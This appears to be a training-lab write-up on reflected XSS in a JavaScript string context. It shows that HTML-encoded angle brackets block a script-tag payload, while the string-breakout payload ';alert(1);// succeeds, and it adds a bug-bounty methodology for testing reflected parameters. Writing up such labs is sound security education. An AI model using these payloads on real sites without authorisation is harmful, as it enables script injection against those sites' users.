## Lab Information

- **Category:** Cross-Site Scripting (XSS)
- **Type:** Reflected XSS
- **Context:** JavaScript String
- **Difficulty:** Apprentice

---

## Objective

Exploit a reflected XSS vulnerability in the search functionality by breaking out of a JavaScript string and executing the `alert()` function.

---

## Vulnerability

The application reflects the `search` parameter inside a JavaScript string.

The application HTML-encodes angle brackets, which prevents a basic HTML-based XSS payload from working.

However, the input is still reflected inside a JavaScript string, allowing the string context to be escaped using a single quote.

---

# Testing Process

## 1. Identify the Reflection

First, submit a unique test value:

```text
testxxs
```

The response contains:

```text
0 search results for 'testxxs'
```

This confirms that the `search` parameter is reflected.

---

## 2. Test a Basic XSS Payload

Try:

```html
<script>alert(1)</script>
```

The application returns:

```html
&lt;script&gt;alert(1)&lt;/script&gt;
```

This indicates that angle brackets are HTML-encoded.

Therefore, the following characters:

```text
<
>
```

cannot be used directly to create a new HTML element.

---

# 3. Analyze the Reflection Context

Instead of continuing to test HTML tags, inspect the surrounding JavaScript.

The reflection occurs inside:

```javascript
<script>
    var searchTerms = '&lt;script&gt;';
    document.write(
        '<img src="/resources/images/tracker.gif?searchTerms='
        + encodeURIComponent(searchTerms)
        + '">'
    );
</script>
```

The important part is:

```javascript
var searchTerms = 'USER_INPUT';
```

Therefore, the input is inside a:

```text
JavaScript String
```

---

# 4. Change the Attack Strategy

Since the input is inside a JavaScript string, the goal is not to inject an HTML tag.

Instead:

```text
Break out of the JavaScript string
        ↓
Inject JavaScript
        ↓
Comment out the remaining code
```

The application uses a single-quoted string:

```javascript
var searchTerms = 'USER_INPUT';
```

So a single quote can be used to terminate the string.

---

# 5. Payload

Payload:

```javascript
';alert(1);//
```

The resulting JavaScript becomes conceptually:

```javascript
var searchTerms = '';alert(1);//';
```

---

# 6. Payload Breakdown

```text
'
```

Closes the existing JavaScript string.

---

```text
;
```

Terminates the current JavaScript statement.

---

```text
alert(1)
```

Executes JavaScript.

---

```text
;
```

Terminates the injected statement.

---

```text
//
```

Comments out the remainder of the original JavaScript line.

---

# 7. Result

The injected JavaScript executes:

```javascript
alert(1)
```

This confirms successful Reflected XSS.

---

# Why `<script>` Failed

The payload:

```html
<script>alert(1)</script>
```

was reflected as:

```html
&lt;script&gt;alert(1)&lt;/script&gt;
```

Because `<` and `>` were encoded, the browser did not interpret the input as an HTML tag.

---

# Why the JavaScript Payload Worked

The application was not only reflecting the input into the page.

It was inserting the input into executable JavaScript:

```javascript
var searchTerms = 'USER_INPUT';
```

Therefore, the correct attack was to escape the JavaScript string rather than the HTML context.

---

# Context Analysis

The important discovery was:

```text
Reflection
    ↓
JavaScript
    ↓
String
    ↓
Single-quoted
```

Therefore:

```text
HTML payload
     ❌

JavaScript string breakout
     ✅
```

---

# Key Takeaways

- Do not assume XSS requires `<script>` tags.
- HTML encoding of `<` and `>` does not necessarily prevent JavaScript-context XSS.
- Always inspect the exact context where the input is reflected.
- JavaScript strings require JavaScript-specific payloads.
- Identify which quote character is used by the application.
- `//` can be useful for commenting out the remaining JavaScript after escaping the string.

---

# Bug Bounty Methodology

When a parameter is reflected:

### 1. Find Reflection

```text
testxxs
```

### 2. Inspect Context

Ask:

```text
HTML?
Attribute?
JavaScript?
URL?
```

### 3. Identify Delimiters

For JavaScript:

```javascript
'USER_INPUT'
```

or:

```javascript
"USER_INPUT"
```

or:

```javascript
`USER_INPUT`
```

### 4. Test Context-Specific Breakout

For a single-quoted JavaScript string, investigate:

```text
'
```

For a double-quoted string:

```text
"
```

For a template literal:

```text
`
```

---

# Testing Checklist

- [x] Identify reflected parameter
- [x] Confirm reflection
- [x] Test basic XSS payload
- [x] Observe HTML encoding
- [x] Inspect JavaScript source
- [x] Identify JavaScript string context
- [x] Identify string delimiter
- [x] Break out of the string
- [x] Inject JavaScript
- [x] Comment out remaining code
- [x] Confirm execution

---
